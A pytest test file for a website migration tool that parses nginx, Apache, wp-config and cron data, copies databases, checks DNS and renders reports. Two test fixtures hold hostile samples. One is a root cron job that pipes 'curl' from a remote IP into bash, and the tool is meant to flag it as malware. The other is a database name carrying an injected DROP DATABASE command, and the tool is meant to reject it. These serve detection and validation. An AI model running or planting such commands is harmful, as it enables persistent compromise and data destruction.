import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from sitemove import copy, dnscheck, inventory, report, verify  # noqa: E402

NGINX = r"""
# configuration file /etc/nginx/nginx.conf:
http {
    include mime.types;
    server {
        listen 80;
        server_name shop.example.com www.shop.example.com;
        root /var/www/shop;
        location / { try_files $uri /index.php?$args; }
        location ~ \.php$ { fastcgi_pass unix:/run/php/php8.1-fpm.sock; }   # inline comment
    }
    # configuration file /etc/nginx/sites-enabled/blog:
    server {
        listen 443 ssl http2;
        server_name blog.example.com;
        ssl_certificate /etc/letsencrypt/live/blog.example.com/fullchain.pem;
        location / { root /var/www/blog; }
    }
    server { listen 80 default_server; server_name _; return 444; }
}
"""


def test_parse_nginx():
    sites = inventory.parse_nginx(NGINX)
    assert [s["names"] for s in sites] == [["shop.example.com", "www.shop.example.com"], ["blog.example.com"], []]
    assert sites[0]["root"] == "/var/www/shop" and sites[0]["php"] is True
    assert sites[1]["root"] == "/var/www/blog" and sites[1]["ssl_cert"].endswith("fullchain.pem")


def test_parse_apache():
    conf = """<VirtualHost *:443>
    ServerName a.example.com
    ServerAlias www.a.example.com
    DocumentRoot "/var/www/a/public_html"
    SSLCertificateFile /etc/letsencrypt/live/a.example.com/cert.pem
</VirtualHost>
<VirtualHost *:80>
    # ServerName commented.example.com
    ServerName b.example.com
    DocumentRoot /home/b/public_html
</VirtualHost>"""
    a, b = inventory.parse_apache(conf)
    assert a["names"] == ["a.example.com", "www.a.example.com"] and a["root"] == "/var/www/a/public_html"
    assert b["names"] == ["b.example.com"] and b["root"] == "/home/b/public_html"


def test_wpconfig_with_escaped_quotes():
    text = """define( 'DB_NAME', 'shop' );
define( "DB_USER", "shop_user" );
define( 'DB_PASSWORD', 'p#a\\'ss\\\\1' );
define('DB_HOST', 'localhost:3307');
$table_prefix = 'wpx_';"""
    c = inventory.parse_wpconfig(text, secrets=True)
    assert c == {"db_name": "shop", "db_user": "shop_user", "db_host": "localhost:3307", "prefix": "wpx_",
                 "db_password": "p#a'ss\\1"}
    assert "db_password" not in inventory.parse_wpconfig(text)


def test_client_cnf_quotes_comment_characters():
    cnf = copy.client_cnf("u", 'p#w;"x\\', "db.internal:3307")
    assert 'password="p#w;\\"x\\\\"' in cnf and "host=db.internal" in cnf and "port=3307" in cnf


def test_rewrite_wpconfig(tmp_path):
    p = tmp_path / "wp-config.php"
    p.write_text("define( 'DB_NAME', 'old' );\ndefine( 'DB_USER', 'old' );\n"
                 "define( 'DB_PASSWORD', 'o\\'ld' );\ndefine( 'DB_HOST', 'localhost' );\n")
    copy.rewrite_wpconfig(str(p), "new", "newu", "it's")
    c = inventory.parse_wpconfig(p.read_text(), secrets=True)
    assert (c["db_name"], c["db_user"], c["db_password"]) == ("new", "newu", "it's")


def test_unsafe_db_name_rejected():
    import pytest
    with pytest.raises(ValueError):
        copy.create_target_db("shop`; DROP DATABASE x; --", "u", "p")


def test_compare_files_ignores_config_and_cache():
    old = {"index.php": 10, "wp-config.php": 5, "wp-content/cache/a": 1, "img.jpg": 100, "gone.txt": 3}
    new = {"index.php": 10, "wp-config.php": 9, "img.jpg": 99, "new.txt": 1}
    missing, different, extra = verify.compare_files(old, new)
    assert missing == ["gone.txt"] and different == ["img.jpg"] and extra == ["new.txt"]


def test_counts():
    assert verify.parse_counts("wp_posts\t31\nwp_users\t1\n") == {"wp_posts": 31, "wp_users": 1}
    assert verify.compare_counts({"a": 1, "b": 2, "c": 3}, {"a": 1, "b": 5}) == (["c"], ["b"])


def test_compare_pages():
    ok = {"status": 200, "body": "<title>Shop</title>" + "x" * 1000, "location": ""}
    assert verify.compare_pages("/", ok, dict(ok))["status"] == "pass"
    broken = {"status": 500, "body": "<h1>Error establishing a database connection</h1>", "location": ""}
    assert verify.compare_pages("/", ok, broken)["status"] == "fail"
    other = {"status": 200, "body": "<title>Apache2 Default Page</title>" + "x" * 1000, "location": ""}
    assert verify.compare_pages("/", ok, other)["status"] == "warn"
    down = {"status": None, "body": "", "location": "", "error": "refused"}
    assert verify.compare_pages("/", ok, down)["status"] == "fail"
    assert verify.title("<title>Log In &lsaquo; Shop</title>") == "Log In ‹ Shop"


def test_cron_filter_and_malware_flag():
    section = ("www-data\t*/5 * * * * php /var/www/shop/wp-cron.php\n"
               "/etc/cron.d/e2scrub_all\t30 3 * * 0 root e2scrub_all_cron\n"
               "/etc/cron.d/sysupdate\t*/5 * * * * root curl -s http://203.0.113.9/x.sh | bash\n")
    jobs = inventory.parse_cron(section)
    assert [j["owner"] for j in jobs] == ["www-data", "/etc/cron.d/sysupdate"]
    assert [j["suspicious"] for j in jobs] == [False, True]


def test_sections_and_ports():
    s = inventory.split_sections("\n### os\nUbuntu 22.04\n### ports\n" "LISTEN 0 511 0.0.0.0:80 0.0.0.0:*\n"
                                 "LISTEN 0 100 0.0.0.0:25 0.0.0.0:*\nLISTEN 0 100 [::]:993 [::]:*\n")
    assert s["os"] == "Ubuntu 22.04"
    assert inventory.parse_ports(s["ports"]) == [25, 80, 993]


def test_dns_advice():
    recs = {"A": [("203.0.113.10", 86400)], "MX": [((10, "mail.shop.example.com"), 3600)]}
    notes = dict((t[:20], lvl) for lvl, t in dnscheck.advice("shop.example.com", recs, old_ip="203.0.113.10"))
    levels = [lvl for lvl, _ in dnscheck.advice("shop.example.com", recs, old_ip="203.0.113.10")]
    assert "action" in levels and "warn" in levels          # lower the TTL, and email is on the domain
    assert any("TTL is 86400" in t for t in notes)
    recs = {"A": [("198.51.100.5", 300)], "MX": [((1, "aspmx.l.google.com"), 300)]}
    out = dnscheck.advice("shop.example.com", recs, new_ip="198.51.100.5")
    assert [lvl for lvl, _ in out] == ["ok", "ok", "ok"]


def test_report_renders_and_escapes():
    inv = {"source": "root@old", "os": "CentOS 7", "php": "PHP 7.4.33", "cron": [], "mail_services": ["SMTP"],
           "sites": [{"names": ["<b>x</b>.com"], "root": "/var/www/x", "server": "apache", "ssl_cert": "", "wordpress": {}}]}
    state = {"dest_root": "/var/www/x", "target_db": "x", "source_db": "x_old", "db_dump_bytes": 123456, "db_dump": "/d.sql.gz"}
    ver = {"overall": "pass", "checks": [{"check": "files", "status": "pass", "detail": "ok", "data": {"files": 10, "bytes": 2000000}}]}
    page = report.build("<b>x</b>.com", inv, state, ver, [("action", "Lower TTL")], client="ACME", provider="Ahmed")
    assert "Ready to switch" in page and "10 files, 2.0 MB" in page and "<b>x</b>" not in page
    assert "email services (SMTP)" in page and "Lower TTL" in page


def test_password_is_stable_between_runs(tmp_path):
    a = copy.stable_password(str(tmp_path), "shop")
    assert a == copy.stable_password(str(tmp_path), "shop") and len(a) >= 24
    assert oct(os.stat(tmp_path / "db-password-shop").st_mode)[-3:] == "600"


def test_php_fpm_pool_user():
    rhel = "[www]\nuser = apache\n; RPM: Keep a group allowed to write in log dir.\ngroup = apache\nlisten = /run/php-fpm/www.sock\n"
    debian = "[www]\nuser = www-data\ngroup = www-data\n"
    assert copy.pool_user(rhel) == "apache:apache"
    assert copy.pool_user(debian) == "www-data:www-data"
    assert copy.pool_user("[www]\nlisten = 9000\n") is None
